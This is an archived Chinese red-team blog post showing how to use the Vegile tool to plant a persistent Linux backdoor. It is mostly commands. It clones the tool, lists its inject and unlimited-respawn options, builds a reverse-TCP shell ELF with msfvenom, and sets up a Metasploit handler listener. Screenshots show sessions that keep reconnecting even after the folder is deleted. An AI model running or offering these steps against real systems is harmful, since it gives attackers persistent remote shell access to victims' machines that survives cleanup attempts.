---
title: Vegile_Linux_Backdoor
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/Vegile-Linux-Backdoor.html
published_at: '2018-01-19'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Metasploit
summary: handler.rc 得到一次会话 并无限制的发送会话 包括把整个文件夹删除 还在 无限制的发送会话
license: 版权归原作者所有
content_hash: sha256:29010802eac018c0ce196015384029a7697c56d622442f697251882cc516cc45
---

> **原文标题**：Vegile_Linux_Backdoor
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/Vegile-Linux-Backdoor.html>
> **发布日期**：2018-01-19 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/3A4BDF482B386E4C1B18FB9DA91E478A.png)

## 视频演示

```stylus
git clone https://github.com/Screetsec/Vegile.git
cd Vegile
chmod +x Vegile
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1516444135450.jpg)

&nbsp;

## Vegile帮助参数

```stylus
Vegile -i / --inject [backdoor/rootkit]  (注入)
Vegile -u / --unlimited [backdoor/rootkit] （无数次）
Vegile -h / --help
```

## 1.首先生成linux 木马

```stylus
msfvenom -a x86 --platform linux -p linux/x86/shell/reverse_tcp LHOST=IP LPORT=PORT -b "\x00" -f elf -o NAME_BACKDOOR
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1516444270799.jpg)

## 2.建立监听

handler.rc

```stylus
use exploit/multi/handler
set PAYLOAD linux/x86/shell/reverse_tcp
set LHOST  192.168.1.100
run
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1516444382477.jpg)

```stylus
msfconsole -r handler.rc
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1516445509621.jpg)

 得到一次会话

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1516445482085.jpg)

## 得到会话

并无限制的发送会话

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1516445549295.jpg)

包括把整个文件夹删除 还在 无限制的发送会话

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1516444498027.jpg)
